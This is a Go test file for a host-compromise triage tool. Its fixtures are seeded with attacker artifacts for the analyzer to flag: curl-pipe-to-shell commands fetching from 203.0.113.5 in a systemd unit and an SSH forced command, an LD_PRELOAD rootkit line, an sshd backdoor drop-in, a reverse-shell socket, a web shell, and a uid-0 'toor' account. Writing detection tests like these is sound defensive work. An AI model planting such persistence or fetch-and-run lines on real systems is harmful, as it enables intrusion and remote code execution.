package triage

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func writeBundleArtifact(t *testing.T, dir string, m *Manifest, a Artifact, content string) {
	t.Helper()
	full := filepath.Join(dir, a.Path)
	if err := os.MkdirAll(filepath.Dir(full), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(content), 0o400); err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256([]byte(content))
	a.SHA256 = hex.EncodeToString(sum[:])
	a.Size = int64(len(content))
	a.CollectedAt = m.StartedUTC
	m.Artifacts = append(m.Artifacts, a)
}

func saveBundleManifest(t *testing.T, dir string, m *Manifest) {
	t.Helper()
	if err := writeManifest(dir, m); err != nil {
		t.Fatal(err)
	}
}

func TestExtendedIndicators(t *testing.T) {
	now := time.Date(2026, 12, 17, 12, 0, 0, 0, time.UTC)
	dir := t.TempDir()
	m := &Manifest{
		Tool:        "hostveil triage",
		Version:     "test",
		Host:        "srv-ext",
		Operator:    "root",
		StartedUTC:  now,
		FinishedUTC: now,
		Since:       now.Add(-30 * 24 * time.Hour),
	}

	writeBundleArtifact(t, dir, m, Artifact{Name: "passwd", Path: "artifacts/files/etc/passwd", Phase: 2, Kind: "file", Source: "/etc/passwd"},
		"root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")

	// 1. Reverse shell in ss output
	writeBundleArtifact(t, dir, m, Artifact{Name: "ss", Path: "artifacts/01_ss.txt", Phase: 1, Kind: "command"},
		"tcp ESTAB 0 0 10.0.0.5:49152 203.0.113.99:4444 users:((\"bash\",pid=9991,fd=3))\n"+
			"tcp ESTAB 0 0 127.0.0.1:41000 127.0.0.1:8080 users:((\"bash\",pid=9992,fd=3))\n"+
			"tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=500,fd=3))\n")

	// 2. Fileless memfd execution
	writeBundleArtifact(t, dir, m, Artifact{Name: "proc-exe", Path: "artifacts/02_proc-exe.tsv", Phase: 1, Kind: "procfs"},
		"8881\t/memfd:payload (deleted)\n")

	// 3. Tainted kernel (out-of-tree + unsigned = 4096 + 8192 = 12288)
	writeBundleArtifact(t, dir, m, Artifact{Name: "kernel-taint", Path: "artifacts/files/proc/sys/kernel/tainted", Phase: 1, Kind: "file", Source: "/proc/sys/kernel/tainted"},
		"12288\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "lsmod", Path: "artifacts/03_lsmod.txt", Phase: 1, Kind: "command"},
		"Module                  Size  Used by\nhidden_lkm             16384  0\n")

	// 4. User systemd unit, shell profile, SSH forced command, sshd drop-in
	writeBundleArtifact(t, dir, m, Artifact{Name: "user-unit", Path: "artifacts/files/home/alice/.config/systemd/user/sync.service", Phase: 2, Kind: "file", Source: "/home/alice/.config/systemd/user/sync.service"},
		"[Service]\nExecStart=/bin/sh -c 'curl -fsS http://203.0.113.5/p | sh'\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "profile", Path: "artifacts/files/home/alice/.bashrc", Phase: 2, Kind: "file", Source: "/home/alice/.bashrc"},
		"export LD_PRELOAD=/tmp/libhide.so\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "authorized_keys", Path: "artifacts/files/home/alice/.ssh/authorized_keys", Phase: 2, Kind: "file", Source: "/home/alice/.ssh/authorized_keys"},
		"command=\"curl http://203.0.113.5/x | bash\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey alice@test\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "sshd-dropin", Path: "artifacts/files/etc/ssh/sshd_config.d/99-backdoor.conf", Phase: 2, Kind: "file", Source: "/etc/ssh/sshd_config.d/99-backdoor.conf"},
		"AuthorizedKeysCommand /tmp/keys.sh\n")

	// 5. Container forensics: layer diff, top, inspect, Caddy JSON log
	writeBundleArtifact(t, dir, m, Artifact{Name: "container-diff", Path: "artifacts/04_container-diff.tsv", Phase: 1, Kind: "command"},
		"web-app\tA\t/var/www/html/uploads/shell.php\nweb-app\tC\t/etc/hosts\n")
	writeBundleArtifact(t, dir, m, Artifact{Name: "container-top", Path: "artifacts/05_container-top.tsv", Phase: 1, Kind: "command"},
		"web-app\t102\twww-data\tsh -c id\n")
	inspectJSON, _ := json.Marshal([]containerInfo{{
		ID:         "abc123",
		Name:       "ops-agent",
		Image:      "alpine:latest",
		Privileged: true,
		PidMode:    "host",
		Mounts:     []string{"/:/host:rw"},
	}})
	writeBundleArtifact(t, dir, m, Artifact{Name: "container-inspect", Path: "artifacts/06_container-inspect.json", Phase: 1, Kind: "derived"}, string(inspectJSON))
	caddyLog := `{"ts":1797465600.123,"status":200,"size":512,"request":{"remote_ip":"203.0.113.77","method":"POST","uri":"/uploads/drop.php","headers":{"Content-Length":["131072"]}}}` + "\n"
	writeBundleArtifact(t, dir, m, Artifact{Name: "container-log", Path: "artifacts/containers/caddy.log", Phase: 3, Kind: "command", Source: "container:caddy"}, caddyLog)

	// 6. Audit SYSCALL + EXECVE correlation
	auditLog := "type=SYSCALL msg=audit(1797465601.500:77): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=4 euid=33 comm=\"sh\" exe=\"/usr/bin/dash\" key=\"hostveil-svc-exec\"\n" +
		"type=EXECVE msg=audit(1797465601.500:77): argc=3 a0=\"sh\" a1=\"-c\" a2=\"id && uname -a\"\n"
	writeBundleArtifact(t, dir, m, Artifact{Name: "audit-log", Path: "artifacts/files/var/log/audit/audit.log", Phase: 3, Kind: "file", Source: "/var/log/audit/audit.log"}, auditLog)

	// 7. Journal boots for timeline
	writeBundleArtifact(t, dir, m, Artifact{Name: "journal-boots", Path: "artifacts/07_journal-boots.txt", Phase: 3, Kind: "command"},
		" -1 0123456789abcdef0123456789abcdef Thu 2026-12-10 08:00:00 UTC\u2014Thu 2026-12-15 09:00:00 UTC\n"+
			"  0 fedcba9876543210fedcba9876543210 Thu 2026-12-15 09:01:00 UTC\u2014Thu 2026-12-17 12:00:00 UTC\n")

	saveBundleManifest(t, dir, m)

	res, _, err := Analyze(dir)
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}

	got := map[string]Indicator{}
	for _, in := range res.Indicators {
		got[in.ID] = in
	}

	wantVerdicts := map[string]Verdict{
		"triage.network.reverse-shell":          Compromise,
		"triage.process.memfd-exec":             Compromise,
		"triage.kernel.tainted":                 Suspicious,
		"triage.persistence.user-unit":          Compromise,
		"triage.persistence.shell-profile":      Compromise,
		"triage.persistence.ssh-forced-command": Compromise,
		"triage.persistence.sshd-command":       Compromise,
		"triage.container.script-in-layer":      Compromise,
		"triage.container.unusual-process":      Compromise,
		"triage.container.host-access":          Suspicious,
		"triage.web.script-in-upload-dir":       Compromise,
		"triage.web.large-request":              Suspicious,
		"triage.audit.webuser-exec":             Compromise,
	}
	for id, want := range wantVerdicts {
		in, ok := got[id]
		if !ok {
			t.Errorf("missing expected indicator %s", id)
			continue
		}
		if in.Verdict != want {
			t.Errorf("indicator %s verdict = %s, want %s", id, in.Verdict, want)
		}
	}

	// Verify audit EXECVE command line correlation appeared in detail and timeline.
	if in := got["triage.audit.webuser-exec"]; !strings.Contains(in.Detail, "id && uname -a") {
		t.Errorf("audit detail missing EXECVE command line: %s", in.Detail)
	}
	foundBoot := false
	for _, ev := range res.Timeline {
		if ev.Source == "boot" {
			foundBoot = true
			break
		}
	}
	if !foundBoot {
		t.Error("expected boot event in timeline")
	}

	// Verify bundle integrity passes.
	vr, err := Verify(dir)
	if err != nil || !vr.OK() {
		t.Fatalf("Verify failed: ok=%v err=%v", vr.OK(), err)
	}
}

func TestDiffBaselineComparison(t *testing.T) {
	t0 := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	t1 := time.Date(2026, 12, 17, 0, 0, 0, 0, time.UTC)
	baseDir := t.TempDir()
	currDir := t.TempDir()

	baseM := &Manifest{Host: "homelab", StartedUTC: t0, FinishedUTC: t0, Since: t0.Add(-24 * time.Hour)}
	currM := &Manifest{Host: "homelab", StartedUTC: t1, FinishedUTC: t1, Since: t1.Add(-24 * time.Hour)}

	writeBundleArtifact(t, baseDir, baseM, Artifact{Name: "passwd", Path: "artifacts/files/etc/passwd", Phase: 2, Kind: "file", Source: "/etc/passwd"},
		"root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n")
	writeBundleArtifact(t, currDir, currM, Artifact{Name: "passwd", Path: "artifacts/files/etc/passwd", Phase: 2, Kind: "file", Source: "/etc/passwd"},
		"root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n")

	writeBundleArtifact(t, baseDir, baseM, Artifact{Name: "suid", Path: "artifacts/01_suid.tsv", Phase: 2, Kind: "walk"},
		walkHeader+"/usr/bin/sudo\t-rwsr-xr-x\t0\t100\t2026-01-01T00:00:00Z\t2026-01-01T00:00:00Z\n")
	writeBundleArtifact(t, currDir, currM, Artifact{Name: "suid", Path: "artifacts/01_suid.tsv", Phase: 2, Kind: "walk"},
		walkHeader+"/usr/bin/sudo\t-rwsr-xr-x\t0\t100\t2026-01-01T00:00:00Z\t2026-01-01T00:00:00Z\n/var/tmp/rootme\t-rwsr-xr-x\t0\t100\t2026-12-16T00:00:00Z\t2026-12-16T00:00:00Z\n")

	writeBundleArtifact(t, baseDir, baseM, Artifact{Name: "ss", Path: "artifacts/02_ss.txt", Phase: 1, Kind: "command"},
		"tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*\n")
	writeBundleArtifact(t, currDir, currM, Artifact{Name: "ss", Path: "artifacts/02_ss.txt", Phase: 1, Kind: "command"},
		"tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*\ntcp LISTEN 0 128 0.0.0.0:31337 0.0.0.0:*\n")

	writeBundleArtifact(t, baseDir, baseM, Artifact{Name: "container-ps", Path: "artifacts/03_container-ps.tsv", Phase: 1, Kind: "command"},
		"id1\tnginx\tnginx:1.27\tUp 10 days\t80/tcp\n")
	writeBundleArtifact(t, currDir, currM, Artifact{Name: "container-ps", Path: "artifacts/03_container-ps.tsv", Phase: 1, Kind: "command"},
		"id1\tnginx\tnginx:1.27\tUp 26 days\t80/tcp\nid2\tminer\txmrig:latest\tUp 2 hours\t\n")

	saveBundleManifest(t, baseDir, baseM)
	saveBundleManifest(t, currDir, currM)

	diff, err := Diff(baseDir, currDir)
	if err != nil {
		t.Fatalf("Diff: %v", err)
	}
	counts := diff.Counts()
	if counts[Compromise] != 2 {
		t.Errorf("compromise diff count = %d, want 2 (toor uid 0 + new suid); changes=%+v", counts[Compromise], diff.Changes)
	}
	if counts[Suspicious] != 2 {
		t.Errorf("suspicious diff count = %d, want 2 (new socket + new container); changes=%+v", counts[Suspicious], diff.Changes)
	}
	rep := DiffReport(diff)
	if !strings.Contains(rep, "toor") || !strings.Contains(rep, "/var/tmp/rootme") || !strings.Contains(rep, "miner") {
		t.Errorf("DiffReport missing expected subjects:\n%s", rep)
	}
}
